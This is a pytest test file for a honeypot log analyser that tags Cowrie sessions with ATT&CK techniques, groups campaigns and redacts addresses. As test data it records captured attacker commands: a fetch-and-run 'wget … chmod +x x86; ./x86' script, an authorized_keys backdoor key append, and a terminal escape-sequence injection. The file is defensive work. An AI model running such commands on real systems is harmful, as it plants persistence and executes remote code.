import gzip
import io
import json
import shutil
from pathlib import Path

import pytest

from honeylab import cli, reader
from honeylab.events import MAX_LINE_BYTES
from honeylab.reader import ReadStats, log_files, read_events

FIXTURE = Path(__file__).parent / "fixtures" / "synthetic.jsonl"
LINES = FIXTURE.read_bytes().splitlines(keepends=True)


@pytest.fixture
def logs(tmp_path: Path) -> Path:
    """The fixture laid out like the bucket: one closed daily file and two hourly live
    snapshots of today's growing log, which repeat each other."""
    daily = tmp_path / "daily" / "i-0abc"
    live = tmp_path / "live" / "i-0abc"
    daily.mkdir(parents=True)
    live.mkdir(parents=True)
    (daily / "cowrie.json.2026-11-30.gz").write_bytes(gzip.compress(b"".join(LINES[:12])))
    (live / "cowrie.json.gz").write_bytes(gzip.compress(b"".join(LINES[12:])))
    (live / "cowrie.json").write_bytes(b"".join(LINES[12:14]))  # an older, shorter copy
    (daily / "cowrie.json.2026-11-29.shipped").write_bytes(b"")
    (tmp_path / "notes.txt").write_text("not a log")
    return tmp_path


def test_finds_logs_and_skips_markers(logs):
    names = [p.name for p in log_files([logs])]
    assert names == ["cowrie.json.2026-11-30.gz", "cowrie.json", "cowrie.json.gz"]


def test_reads_gzip_and_plain_and_drops_repeats(logs):
    stats = ReadStats()
    events = read_events([logs], stats)
    assert len(events) == 15
    assert stats.files == 3 and stats.duplicates == 2 and stats.problems == []


def test_reading_twice_gives_the_same_events(logs):
    assert read_events([logs, logs / "live"]) == read_events([logs])


def test_gzip_detected_by_content_not_name(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(gzip.compress(FIXTURE.read_bytes()))
    assert len(read_events([tmp_path])) == 15


def test_endless_line_is_skipped_and_the_rest_read(tmp_path):
    huge = b'{"input": "' + b"A" * (5 * MAX_LINE_BYTES) + b'"}\n'
    (tmp_path / "cowrie.json").write_bytes(LINES[0] + huge + LINES[1])
    stats = ReadStats()
    assert len(read_events([tmp_path], stats)) == 2
    assert stats.parse.rejected == {"line too long": 1}


def test_endless_line_without_newline_at_end_of_file(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(LINES[0] + b"x" * (3 * MAX_LINE_BYTES))
    stats = ReadStats()
    assert len(read_events([tmp_path], stats)) == 1
    assert stats.parse.rejected == {"line too long": 1}


def test_gzip_bomb_stops_at_the_cap(tmp_path, monkeypatch):
    monkeypatch.setattr(reader, "MAX_FILE_BYTES", 10_000)
    bomb = b"".join(LINES) + b"\n" * 1_000_000
    (tmp_path / "cowrie.json.gz").write_bytes(gzip.compress(bomb))
    stats = ReadStats()
    events = read_events([tmp_path], stats)
    assert len(events) == 15  # what came before the padding is kept
    assert stats.problems == [("cowrie.json.gz", "over the size cap, rest skipped")]


def test_corrupt_gzip_keeps_what_was_read(tmp_path):
    data = gzip.compress(FIXTURE.read_bytes() * 50)
    (tmp_path / "cowrie.json.gz").write_bytes(data[: len(data) // 2])
    stats = ReadStats()
    read_events([tmp_path], stats)
    assert stats.problems == [("cowrie.json.gz", "unreadable or corrupt, rest skipped")]


# --- honeylab sessions -------------------------------------------------------------------


def run(*argv: str) -> tuple[int, str, str]:
    out, err = io.StringIO(), io.StringIO()
    code = cli.main(list(argv), out, err)
    return code, out.getvalue(), err.getvalue()


def test_sessions_summary(logs):
    code, out, _ = run("sessions", str(logs))
    assert code == 0
    assert "lines 17, lines rejected 0, events 15 (repeats dropped 2)" in out
    assert "sessions 2 (ssh 1, telnet 1), partial 0, logged in 1" in out
    assert "login attempts 4 (accepted 1), commands 3, downloads 1 (failed 0)" in out


def test_summary_counts_sessions_per_technique(logs):
    _, out, _ = run("sessions", str(logs))
    assert "techniques (sessions with each):" in out
    assert "  T1105           1  Ingress Tool Transfer" in out
    assert "T1110.003" not in out


def test_no_techniques_no_heading(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(b"".join(LINES[12:]))  # the telnet session
    _, out, _ = run("sessions", str(tmp_path))
    assert "techniques" not in out


def test_sessions_list(logs):
    code, out, _ = run("sessions", str(logs), "--list")
    assert code == 0
    assert "2026-11-30 10:00:00 a1b2c3d4e5f6 ssh        9.1     1/3     3   1  SSH-2.0-Go" in out


def test_list_shows_each_sessions_techniques(logs):
    _, out, _ = run("sessions", str(logs), "--list")
    bot = next(line for line in out.splitlines() if "a1b2c3d4e5f6" in line)
    assert bot.rstrip().endswith("T1078,T1082,T1098.004,T1105,T1110.001")
    telnet = next(line for line in out.splitlines() if "0f0e0d0c0b0a" in line)
    assert "T1" not in telnet


def test_output_never_contains_ip_addresses(logs):
    _, out, _ = run("sessions", str(logs), "--list")
    for ip in ("203.0.113.7", "2001:db8::42", "198.51.100.20", "10.42.0.10"):
        assert ip not in out


def test_hostile_client_version_is_escaped(tmp_path):
    hostile = json.loads(LINES[1])
    hostile["version"] = "SSH-2.0-\x1b]0;pwned\x07\x1b[2J"
    (tmp_path / "cowrie.json").write_bytes(LINES[0] + json.dumps(hostile).encode() + b"\n")
    _, out, _ = run("sessions", str(tmp_path), "--list")
    assert "\x1b" not in out and "\x07" not in out
    assert "SSH-2.0-\\x1b]0;pwned\\x07" in out  # escaped, then cut to the column


def test_rejected_lines_reported_by_reason(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(LINES[0] + b"garbage\n" + b"[]\n")
    _, out, _ = run("sessions", str(tmp_path))
    assert "rejected: line is not a JSON object: 1" in out
    assert "rejected: line is not valid JSON: 1" in out
    assert "garbage" not in out


def test_partial_sessions_are_flagged(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(b"".join(LINES[3:8]))
    _, out, _ = run("sessions", str(tmp_path), "--list")
    assert "partial 1" in out and "* partial" in out


def test_limit(logs):
    _, out, _ = run("sessions", str(logs), "--list", "--limit", "1")
    assert "0f0e0d0c0b0a" in out and "a1b2c3d4e5f6" not in out
    assert "(1 older sessions not shown" in out


def test_no_logs_is_an_error(tmp_path):
    code, out, err = run("sessions", str(tmp_path))
    assert code == 2 and "no Cowrie logs" in err and out == ""


def test_missing_path_is_warned_about(logs):
    code, out, err = run("sessions", str(logs), str(logs / "typo"))
    assert code == 0 and "sessions 2" in out
    assert "typo does not exist" in err


def test_copied_fixture_folder_works(tmp_path):
    shutil.copy(FIXTURE, tmp_path / "cowrie.json")
    code, out, _ = run("sessions", str(tmp_path))
    assert code == 0 and "sessions 2" in out


# --- honeylab show -----------------------------------------------------------------------


def test_show_prints_evidence_for_each_technique(logs):
    code, out, _ = run("show", "a1b2", str(logs))
    assert code == 0
    assert "session a1b2c3d4e5f6 on web-prod-02" in out
    assert "T1098.004 Account Manipulation: SSH Authorized Keys" in out
    assert "https://attack.mitre.org/techniques/T1098/004/" in out
    assert 'command: echo "ssh-rsa' in out
    assert "download: hxxp://198.51.100[.]20/x86 (5e88" in out


def test_show_session_without_techniques(logs):
    _, out, _ = run("show", "0f0e", str(logs))
    assert "techniques: none" in out and "admin / admin (failed)" in out


def test_show_never_prints_the_source_address(logs):
    _, out, _ = run("show", "a1b2", str(logs))
    assert "203.0.113.7" not in out


def test_show_unknown_session(logs):
    code, _, err = run("show", "ffff", str(logs))
    assert code == 1 and "no session starting with ffff" in err


def test_show_warns_about_missing_paths_too(logs):
    code, _, err = run("show", "a1b2", str(logs), str(logs / "typo"))
    assert code == 0 and "typo does not exist" in err


# --- honeylab downloads ------------------------------------------------------------------


def test_downloads_lists_each_hash(logs):
    code, out, _ = run("downloads", str(logs))
    assert code == 0
    sha = "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"
    row = next(line for line in out.splitlines() if line.startswith(sha))
    assert row.split()[1:5] == ["1", "1", "1", "1"]
    assert "198.51.100.20" not in out and "203.0.113.7" not in out


def test_downloads_when_there_are_none(tmp_path):
    (tmp_path / "cowrie.json").write_bytes(b"".join(LINES[12:]))
    _, out, _ = run("downloads", str(tmp_path))
    assert "no files were downloaded" in out


def test_show_lists_installed_key_fingerprints(tmp_path):
    from test_indicators import fake_key

    from honeylab.indicators import key_fingerprint

    material = fake_key()
    line = json.loads(LINES[6])
    line["input"] = f'echo "ssh-ed25519 {material} mdrfckr" >> ~/.ssh/authorized_keys'
    (tmp_path / "cowrie.json").write_bytes(LINES[0] + json.dumps(line).encode() + b"\n")
    _, out, _ = run("show", "a1b2", str(tmp_path))
    assert "installed keys:" in out
    assert f"{key_fingerprint('ssh-ed25519', material)} ssh-ed25519 mdrfckr" in out


# --- honeylab campaigns ------------------------------------------------------------------


def two_bots_same_script(tmp_path: Path) -> Path:
    """The fixture's bot session, and a second bot running the same script from another
    address with another download server."""
    second = []
    for raw in LINES[:12]:
        event = json.loads(raw)
        event["session"] = "b2b2b2b2b2b2"
        event["src_ip"] = "198.51.100.77"
        event["timestamp"] = event["timestamp"].replace("T10:", "T11:")
        for field in ("input", "url"):
            if field in event:
                event[field] = event[field].replace("198.51.100.20", "203.0.113.50")
        second.append(json.dumps(event).encode() + b"\n")
    (tmp_path / "cowrie.json").write_bytes(b"".join(LINES[:12]) + b"".join(second))
    return tmp_path


def test_campaigns_lists_the_shared_script(tmp_path):
    code, out, _ = run("campaigns", str(two_bots_same_script(tmp_path)))
    assert code == 0
    row = out.splitlines()[1].split()
    assert row[1:3] == ["2", "2"]  # two sessions, two sources
    assert "file+shape" in out  # same file hash and same command shape
    assert "T1105" in out
    for ip in ("203.0.113.7", "198.51.100.77", "198.51.100.20", "203.0.113.50"):
        assert ip not in out


def test_no_campaigns(logs):
    _, out, _ = run("campaigns", str(logs))
    assert "no campaigns" in out


def test_campaign_detail(tmp_path):
    folder = two_bots_same_script(tmp_path)
    _, listing, _ = run("campaigns", str(folder))
    campaign_id = listing.splitlines()[1].split()[0]
    code, out, _ = run("campaigns", str(folder), "--id", campaign_id.lower())
    assert code == 0
    assert f"campaign {campaign_id}: 2 sessions from 2 sources" in out
    assert "id from: file 5e884898da280471" in out  # a file outranks a shape
    assert "cd /tmp; wget <url>; chmod +x x86; ./x86" in out
    assert "SSH-2.0-Go  hassh 0a07365cc01fa9fc82608ba4019af499" in out
    assert "a1b2c3d4e5f6" in out and "b2b2b2b2b2b2" in out
    for ip in ("203.0.113.7", "198.51.100.77"):
        assert ip not in out


def test_unknown_campaign(tmp_path):
    code, _, err = run("campaigns", str(two_bots_same_script(tmp_path)), "--id", "X-00000000")
    assert code == 1 and "no campaign X-00000000" in err


def test_show_names_the_campaign(tmp_path):
    _, out, _ = run("show", "a1b2", str(two_bots_same_script(tmp_path)))
    assert "  campaign F-" in out and "(with 1 other sessions)" in out


def test_show_without_campaign(logs):
    _, out, _ = run("show", "a1b2", str(logs))
    assert "campaign" not in out


# --- brute force across connections in the CLI -------------------------------------------


def one_guess_per_connection(tmp_path: Path, guesses: int = 6) -> Path:
    lines = []
    for i in range(guesses):
        base = {"session": f"{i:012x}", "src_ip": "198.51.100.9", "sensor": "web-prod-02"}
        ts = f"2026-11-30T10:{i:02d}:00Z"
        lines.append(
            {**base, "eventid": "cowrie.session.connect", "timestamp": ts, "protocol": "ssh"}
        )
        lines.append(
            {
                **base,
                "eventid": "cowrie.login.failed",
                "timestamp": ts,
                "username": "root",
                "password": f"pw{i}",
            }
        )
    (tmp_path / "cowrie.json").write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    return tmp_path


def test_sessions_counts_guessing_spread_over_connections(tmp_path):
    _, out, _ = run("sessions", str(one_guess_per_connection(tmp_path)), "--list")
    assert "  T1110.001       6  Brute Force: Password Guessing" in out
    assert out.count("T1110.001") == 7  # the summary line and each of the six rows


def test_show_explains_the_source_evidence(tmp_path):
    _, out, _ = run("show", "000000000003", str(one_guess_per_connection(tmp_path)))
    assert "source: 6 passwords for root over 6 connections from this source" in out
    assert "198.51.100.9" not in out


# --- redaction in the CLI ----------------------------------------------------------------


def test_show_defangs_urls_and_addresses(logs):
    _, out, _ = run("show", "a1b2", str(logs))
    assert "wget hxxp://198.51.100[.]20/x86" in out
    assert "download: hxxp://198.51.100[.]20/x86 (5e88" in out
    assert "http://" not in out and "198.51.100.20" not in out


# --- honeylab sources --------------------------------------------------------------------


def origin_table(tmp_path: Path) -> Path:
    from test_origins import TABLE_LINES

    path = tmp_path / "ip2asn.tsv"
    path.write_text("\n".join(TABLE_LINES) + "\n")
    return path


def test_sources_by_network_and_country(logs, tmp_path, monkeypatch):
    monkeypatch.delenv("HONEYLAB_ASN_TABLE", raising=False)
    table = str(origin_table(tmp_path))
    code, out, _ = run("sources", str(logs), "--table", table)
    assert code == 0
    assert "AS64502 EXAMPLE-CLOUD" in out and "AS64503 EXAMPLE-V6" in out
    _, by_country, _ = run("sources", str(logs), "--table", table, "--by", "country")
    assert by_country.splitlines()[0].startswith("country")
    assert {"CN", "US"} <= {line.split()[0] for line in by_country.splitlines()[1:]}


def test_sources_without_a_table(logs, tmp_path, monkeypatch):
    monkeypatch.delenv("HONEYLAB_ASN_TABLE", raising=False)
    monkeypatch.chdir(tmp_path)
    code, _, err = run("sources", str(logs))
    assert code == 2 and "iptoasn.com" in err


def test_sources_with_a_broken_table(logs, tmp_path):
    bad = tmp_path / "bad.tsv"
    bad.write_text("nothing useful\n")
    code, _, err = run("sources", str(logs), "--table", str(bad))
    assert code == 2 and "bad.tsv has no usable ranges" in err


def test_show_prints_a_summary(logs):
    _, out, _ = run("show", "a1b2", str(logs))
    line = next(x for x in out.splitlines() if x.startswith("  summary: "))
    assert "got in as" in line and "T1098.004" in line and '"198.51.100[.]20"' in line


# --- honeylab summaries ------------------------------------------------------------------


def test_summaries_one_line_per_session_newest_last(logs):
    code, out, _ = run("summaries", str(logs))
    lines = out.splitlines()
    assert code == 0 and len(lines) == 2
    assert lines[0].startswith("a1b2c3d4e5f6  SSH session on ")
    assert lines[1].startswith("0f0e0d0c0b0a  ") and "none worked" in lines[1]


def test_summaries_limit(logs):
    _, out, _ = run("summaries", str(logs), "--limit", "1")
    assert out.startswith("0f0e0d0c0b0a  ") and "a1b2c3d4e5f6" not in out
    assert out.splitlines()[-1] == "(1 older sessions not shown; --limit 0 for all)"


def test_summaries_without_sessions(tmp_path):
    (tmp_path / "cowrie.json").write_text("")
    code, out, _ = run("summaries", str(tmp_path))
    assert code == 0 and out == "no sessions in these logs\n"


def test_summaries_no_logs_is_an_error(tmp_path):
    code, out, err = run("summaries", str(tmp_path))
    assert code == 2 and "no Cowrie logs" in err and out == ""
